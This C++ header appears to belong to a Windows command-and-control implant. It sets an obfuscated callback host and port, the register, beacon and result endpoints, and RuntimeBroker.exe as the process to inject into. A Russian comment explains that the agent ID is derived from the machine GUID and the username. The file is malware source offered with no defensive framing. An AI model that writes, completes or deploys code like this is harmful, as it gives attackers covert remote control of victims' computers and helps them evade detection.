#pragma once
#include <windows.h>
#include <wininet.h>        
#include "crt/Mystring.h"
#include "crt/MyWstring.h"
#include "Utils/obfuscate.h"

// AGENT_ID больше не задаётся на этапе сборки:
// ID вычисляется на старте как UUIDv5(MachineGuid + username) —
// детерминированный, одинаковый при каждом запуске на данной машине.
// См. core/AgentId.h / ComputeAgentId().
#define LHOST                AY_OBFUSCATE(L"192.168.0.104")
#define LPORT                8443
#define REGISTER_ENDPOINT    AY_OBFUSCATE(L"/register")
#define BEACON_ENDPOINT      AY_OBFUSCATE(L"/beacon")
#define RESULT_ENDPOINT      AY_OBFUSCATE(L"/result")
#define INJECT_PATH          AY_OBFUSCATE(L"C:\\Windows\\System32\\RuntimeBroker.exe")

struct AgentConfig {
    MyString       AgentID;
    const wchar_t* HOST;
    INTERNET_PORT  PORT;
    const wchar_t* RegisterEndpoint;
    const wchar_t* BeaconLoopEndpoint;
    const wchar_t* ResultEndpoint;
    const wchar_t* pathToInject;
};

AgentConfig GetAgentConfig();